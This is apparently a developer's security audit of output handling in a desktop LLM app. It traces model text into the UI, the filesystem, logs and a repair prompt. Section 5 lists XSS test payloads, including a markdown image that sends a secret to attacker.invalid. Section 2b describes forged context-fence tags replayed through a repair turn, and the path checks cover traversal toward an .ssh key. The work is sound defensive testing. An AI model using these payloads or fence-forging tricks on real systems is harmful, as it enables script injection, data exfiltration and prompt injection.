# Improper Output Handling (OWASP LLM10)

Desktop. Status: audited twice. The first pass found no defect in the four
original sinks. The **second pass, re-run after the misinformation (LLM07)
work, found one real gap and fixed it** — see §2b. Not yet committed; see
`docs/security/HANDOFF.md`.

> **Why there are two passes.** LLM07 changed the Ask output path: it added a
> repair turn that feeds model output *back into a prompt*, and it started
> putting document-derived text into `Answer.warnings`. Both are new sinks that
> did not exist when the first audit ran. That is the general lesson worth
> keeping: an LLM10 result is only valid for the pipeline that was audited, so
> any change to what happens after generation re-opens it.

## 1. The real problem

Every sink downstream of a model call is a place where "the model said so"
could turn into "and therefore the app did it." LLM10 is specifically about
what happens *after* generation: does the answer text get parsed as markup,
does a link get followed, does an image get fetched, does a filesystem call
get made on the model's word alone. [`PROMPT_INJECTION_SECURITY.md`](PROMPT_INJECTION_SECURITY.md)
already establishes that a persuaded model can produce arbitrary text; this
document is about what OmniFile does with that text once it has it.

Four sinks were in scope: the Ask answer as rendered in the React/Tauri UI,
the Organization agent's file moves against the real filesystem, VLM captions
as they flow into the DB/search/UI, and anything model-derived that reaches
logs or a terminal.

## 2. What was audited, and what was found

**Ask → React/Tauri renderer.** Traced the full path: `AnswerService` → SSE
frame (`sse_frame`, `json.dumps`-encoded) → `real-ask.ts` (`JSON.parse`, never
`eval`/regex-parsed) → `ask-store` → [`render-answer.tsx`](../../omnifile/apps/ui/src/features/ask/lib/render-answer.tsx),
which builds a plain array of strings and one styled `<span>` per `[n]`
citation marker, returned as React children. There is **no Markdown-to-HTML
step anywhere in the UI** — `package.json` carries no `react-markdown`,
`marked`, or `dompurify`, and a repo-wide search found zero uses of
`dangerouslySetInnerHTML`, `innerHTML`, `document.write`, or an autolinker in
`apps/ui/src`. Model text becomes a React text node, which React escapes on
render by construction — it cannot become a live `<script>`, `<img>`,
`<iframe>`, or `<a href="javascript:...">` no matter what characters it
contains, because nothing in the pipeline ever calls an HTML parser on it.

Also checked the citation panel, the Organization rationale text
(`OrganizationTree.tsx`), and search snippet highlighting
([`highlight.tsx`](../../omnifile/apps/ui/src/features/search/lib/highlight.tsx))
— all three build React node trees from untrusted text the same way; none use
`innerHTML`. The document preview dialog renders a **server-rasterized page
image** (`<img src={blob-url}>` from bytes the backend generated), not raw
model or extracted text, so it isn't a text-injection sink at all.

Tauri's own CSP (`src-tauri/tauri.conf.json`) is the second, independent
layer: `default-src 'self'` with no `script-src` override means only
same-origin scripts run — no inline `<script>`, no `javascript:` URL, no
`eval` — even if some future code path did splice model text into the DOM.
`img-src` is scoped to `self`/`asset:`/`data:`, so an attacker-controlled
remote image host wouldn't load even from a legitimate `<img>` tag.

**Result: no gap.** The Ask renderer was already safe by construction before
this audit — plain-text React children plus a CSP that blocks inline
execution as a second layer. Nothing here needed a fix; see §5 for the test
that now proves and pins it.

**Organization → filesystem actions.** [`path_safety.py`](../../omnifile/modules/agentic/domain/path_safety.py)
(landed under the prompt-injection work, PR #14) already does exactly what
this category asks for: `validate_move` rejects `..` traversal, requires both
endpoints to resolve inside the user's selected root, and requires the source
to be a member of the actual scanned file set — a plan can't reach
`root/.ssh/id_rsa` just because containment alone would allow it. It runs
**twice**: once at planning and again immediately before each filesystem call
in `nodes.py`, because a human-approval interrupt sits between the two and the
plan could theoretically be tampered with in between. Confirmed both call
sites are still wired (`grep` for `validate_move` in `modules/agentic`) and
re-ran the existing suite —
[`test_organization_agent.py`](../../tests/unit/test_organization_agent.py),
[`test_organization_agent_e2e.py`](../../tests/unit/test_organization_agent_e2e.py),
and the path-safety cases in
[`test_prompt_injection.py`](../../tests/unit/test_prompt_injection.py)
(traversal, absolute-path escape, outside-the-scanned-set, sibling-prefix
confusion like `docs` vs `docs-evil`) — 71 tests, all passing. Already safe;
not redesigned, per the task's own instruction not to.

**VLM output → DB/Search/UI.** `image_worker.py` writes `analysis.caption`
into chunk text and `MetadataDB.update_fields(title=..., summary=...)`, both
of which later render through the same plain-text React paths as Ask
(`highlight.tsx` for search snippets, plain JSX text elsewhere) — no separate
sink, no separate risk.

**Logs/terminal.** Grepped every `logger.*` call across `apps/` and `modules/`
for anything that logs raw model-generated content. None do: log lines carry
file paths, job IDs, counts, and status enums — never `analysis.caption`,
`answer.text`, or chunk content. The one place a model-adjacent string *is*
logged is `apps/api/routes/ask.py`'s exception handler, which logs the user's
own question (not model output) via `%r` — Python's `repr()`, which escapes
control characters, so even a pathological question can't emit raw ANSI
terminal-escape sequences into the log stream.

## 2b. Second pass — the two sinks LLM07 added

**The repair turn re-injects model output into the prompt. This was a real gap
and is now fixed.** `AnswerService._grounded_text` retries a failed answer by
appending it as an assistant message and asking for a correction. That echoed
text was going back **raw**.

Why it matters: the answer being echoed was produced *from* attacker-
controllable passages, so a document that talks the model into emitting
`</untrusted_retrieved_context>` gets that closing tag replayed — and the
repair turn sits *after* the trailing guard and the fenced question, which is
precisely the position the fence exists to defend. It is the one place in the
system where model output re-enters a privileged sink, which is exactly what
LLM10's target statement forbids without deterministic validation.

The fix is one call to the **existing** shared `sanitize_untrusted_text` (no
new sanitizer invented — it is the same function retrieved passages already
get). It rewrites forged fence tags and chat role tokens and nothing else, so
the prose being corrected survives intact; a test pins that, because a
sanitizer that mangled the answer would break the repair it enables.

**Document text now reaches backend-built warning strings — safe, and provably
so.** `_conflict_warnings` interpolates a subject and two values lifted from
retrieved passages. Those are safe by construction of the *extractors*, not
merely by React escaping them later: subjects come from `[a-z][a-z\-']+` and
values from a digits/currency/units pattern, so a passage cannot push an angle
bracket or quote into the string at all. Verified directly — a passage reading
`<script>alert(1)</script> payment terms … 30 days` yields the subject
`due invoice payment terms` and the value `30 days`.

`_injection_warnings` interpolates a **filename**, which *is* attacker-
influenced (a crafted name is legal on Linux, macOS and Drive). It stays inert
for the same reason the answer text does — React renders it as a text node —
and it is deliberately the bare filename, not the path, so a screenshotted
warning does not carry the user's directory layout.

One incidental finding, documented rather than fixed: `Path.name` splits on the
**host** OS's separators, so a Linux-authored filename containing `/` (e.g.
`</script>.pdf`) is truncated when the desktop app runs on Windows. Harmless —
the result is still inert data, and it only ever shortens what is displayed.

**Also re-confirmed this pass:** no model or VLM text reaches a shell, `eval`,
or string-built SQL. `subprocess` appears once (`git rev-parse` for benchmark
provenance) with a fixed argv and no `shell=True`. Every chunk/metadata write
is parameterised (`%(text)s` bind params in `postgres_chunks.py`,
`buffer.py`) — VLM captions are values, never SQL fragments. Organization's
`validate_move` is still called at both checkpoints (`nodes.py:435` at
planning, `nodes.py:531` after the approval interrupt).

## 3. What secures each sink today

| Sink | Mechanism | Where |
|---|---|---|
| Ask answer text | No Markdown/HTML parser exists; React escapes all text children | [`render-answer.tsx`](../../omnifile/apps/ui/src/features/ask/lib/render-answer.tsx) |
| Ask answer text (defense in depth) | CSP blocks inline script/`javascript:`/`eval` even if a parser were added later | [`src-tauri/tauri.conf.json`](../../omnifile/apps/ui/src-tauri/tauri.conf.json) |
| SSE transport | `json.dumps`/`JSON.parse` — model text can't break frame structure | [`wire.py`](../../omnifile/apps/api_shared/wire.py), [`real-ask.ts`](../../omnifile/apps/ui/src/lib/api/real-ask.ts) |
| Search snippets, citation rows | Same plain-React-node pattern, no `innerHTML` | [`highlight.tsx`](../../omnifile/apps/ui/src/features/search/lib/highlight.tsx) |
| Document preview | Server-rasterized page image, not model text | [`document-preview-dialog.tsx`](../../omnifile/apps/ui/src/components/shared/document-preview-dialog.tsx) |
| Organization file moves | Deterministic, model-blind path validation, applied twice | [`path_safety.py`](../../omnifile/modules/agentic/domain/path_safety.py) |
| Logs | Never logs raw model content; `%r` on the one user-string that is logged | `apps/api/routes/ask.py` and throughout `modules/` |
| **Model output re-entering the prompt** (repair turn) | `sanitize_untrusted_text` on the echoed answer — **added in the second pass** | [`answer_service.py`](../../omnifile/modules/generation/application/answer_service.py) |
| **Conflict warnings** | Extractors are character-class bound, so markup cannot enter the string | [`conflict.py`](../../omnifile/modules/generation/domain/conflict.py) |
| VLM captions → Postgres | Bound parameters (`%(text)s`), never string-built SQL | `postgres_chunks.py`, `buffer.py` |

## 4. What changed on this branch

| File | Change |
|---|---|
| [`omnifile/apps/ui/src/features/ask/lib/render-answer.test.tsx`](../../omnifile/apps/ui/src/features/ask/lib/render-answer.test.tsx) | new (pass 1) — adversarial payload tests |
| [`omnifile/modules/generation/application/answer_service.py`](../../omnifile/modules/generation/application/answer_service.py) | **pass 2 — the only production change**: sanitize the answer echoed into the repair turn |
| [`tests/unit/test_output_handling.py`](../../tests/unit/test_output_handling.py) | new (pass 2) — 8 backend output-sink tests |
| `docs/security/OUTPUT_HANDLING.md` | this document |

Pass 1 changed no production code, because none needed changing. Pass 2 changed
exactly one line of behaviour, in shared `modules/`, so cloud inherits it.

## 5. Tests and verification

**Automated** — `render-answer.test.tsx`, 7 tests, run via `pnpm test`
(Vitest + Testing Library). Feeds `renderAnswerText` the exact adversarial
set and asserts on the real DOM, not the source string:

```
<script>alert(1)</script>                         -> 0 <script> elements, text preserved verbatim
<img src=x onerror=alert(1)>                       -> 0 <img> elements
[click](javascript:alert(1))                        -> 0 <a> elements
![x](https://attacker.invalid/SECRET)               -> 0 <img> elements
<iframe src="https://attacker.invalid"></iframe>    -> 0 <iframe> elements
all five combined in one answer                     -> 0 script/img/iframe/a elements total
"...[1]...[2]..." (clean text)                      -> still renders two styled citation markers
```

The last case matters as much as the first six: it proves the fix path
(there wasn't one) didn't need to exist, because normal safe text was never
at risk of being mangled by a parser that isn't there.

**Live, in the running app** (`pnpm dev`, backend `fetch` stubbed at the
network boundary to return the payload as an SSE `done` frame, so the exact
bytes the real backend would emit reach the real Ask UI): submitted the
combined payload as an answer and inspected the live DOM.

```
container.innerHTML   -> "&lt;script&gt;alert(1)&lt;/script&gt;\n&lt;img ...&gt;..."   (HTML-entity escaped)
querySelectorAll('script, img, iframe, a')          -> 0 elements, in the answer card
window.alert override                                -> never called
network log                                          -> no request to attacker.invalid
```

Confirms the unit-test result against the actual rendered app, not just
jsdom: the payload reaches the DOM as inert, escaped text, nothing executes,
and nothing phones home.

**Regression:** UI suite — 7 files, 28 tests, all passing
(`cd omnifile/apps/ui && pnpm test`). Backend — 71 tests across
`test_organization_agent[.py|_e2e.py]` and `test_prompt_injection.py`, all
passing, confirming the path-safety gate is untouched and still enforced.

### Second pass

[`tests/unit/test_output_handling.py`](../../tests/unit/test_output_handling.py)
— 8 tests covering the sinks that never reach a browser: forged fences and
chat role tokens cannot be replayed through the repair turn, the answer's real
prose survives sanitising, HTML in an answer is deliberately *not* mangled on
the way back (it is inert to a prompt, and the browser-side proof is what makes
it safe to display), conflict warnings cannot carry markup, and the injection
warning shows a filename without its directory.

It shares one `PAYLOAD` constant with the UI-side test so both halves stay
pinned to the same adversarial set rather than drifting into two different
notions of "malicious".

**Live, in the running desktop app**, with the payload injected into **both**
channels at once — the answer text *and* the two `warnings` entries:

```
answer card    -> 0 script / 0 img / 0 iframe / 0 anchor elements
warning banner -> 0 script / 0 img / 0 iframe / 0 anchor elements
inline scripts containing alert(1)      -> 0
window.alert override                    -> never called
performance.getEntriesByType('resource') -> 167 loads, 0 to attacker.invalid
  external origins seen                  -> only http://127.0.0.1:8000 (own backend)
```

Resource timing rather than a `fetch` wrapper on purpose: an auto-fetched
remote image or an iframe never goes through `fetch`, so a fetch-only log would
have proved nothing about exactly the payloads that matter most here.

**Regression (pass 2):** 409 backend unit tests pass (up from 401; the 2
`test_retrieval` failures remain the pre-existing ones in `CLAUDE.md`). UI: 28
tests, `tsc -b` and `eslint` clean. The 117 tests across the misinformation,
generation, injection and organization suites all still pass — confirming the
new sanitising did not disturb the repair path it runs inside.

## 6. Remaining trade-offs / honest limits

- **An LLM10 audit expires when the pipeline changes.** This one did, once,
  within a single work session: LLM07 added two sinks and one of them was a
  real gap. Any future change to what happens *after* generation — a new
  warning channel, a tool call, a second model turn, an export format — needs
  this re-run, not assumed.
- **This proves the current renderer, not a future one.** If Markdown
  rendering is ever added to Ask (a reasonable product ask — the model does
  write lists and code blocks in prose form today, just unrendered), it
  **must** go through a sanitizer (e.g. `rehype-sanitize` with a strict
  schema) and the adversarial payload in this document must be re-run against
  it before merge. The CSP is real defense in depth but is not a substitute
  for sanitizing on the way in.
- **The CSP has no `script-src` override**, so it inherits `default-src
  'self'` — deliberately not loosened for this work. If a future change adds
  one, it must not add `'unsafe-inline'` or `'unsafe-eval'`, or this
  document's second layer stops existing.
- **Organization's protection is unchanged, not re-designed.** This audit
  confirmed `path_safety.py` still blocks the adversarial cases and is still
  called at both checkpoints; it does not add new coverage there. If that
  changes (e.g., the agent gains new tools beyond move/rename), it needs its
  own audit, not an assumption that this one still applies.
- **Cloud was not independently verified.** The Ask pipeline is shared code
  (`apps/api_shared/wire.py`, the same `render-answer.tsx`), so the same
  analysis applies structurally, but no live verification was run against
  `apps/api_cloud` specifically — consistent with the caveat already recorded
  in `HANDOFF.md` §4c for the rest of this work.
- **Log auditing is grep-based, not exhaustive.** It found every current
  `logger.*` call site logging model content (none), but a future change
  could add one without anyone re-running this check. There's no automated
  guard against it, the same honest limit `HANDOFF.md` records for credential
  redaction.
